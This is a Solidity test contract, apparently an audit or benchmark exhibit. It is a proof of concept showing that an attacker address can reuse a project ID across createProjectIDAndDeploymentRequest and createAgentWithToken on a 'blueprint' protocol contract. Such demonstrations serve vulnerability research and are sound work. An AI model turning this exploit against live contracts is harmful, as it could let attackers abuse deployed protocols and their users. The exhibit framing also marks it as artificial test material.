// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L09_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Setup payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("project");
        string memory prop = "proposal";
        string memory url1 = "url1";
        string memory url2 = "url2";

        // First: direct deployment request
        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url1);
        assertTrue(req1 != bytes32(0), "first request failed");

        // Second: cross-function collision via createAgentWithToken with same projectId
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithToken.selector,
                pid,
                prop,
                address(0),
                url2,
                address(mockToken)
            )
        );
        assertTrue(ok, "second call reverted; no cross-function collision");
    }
}
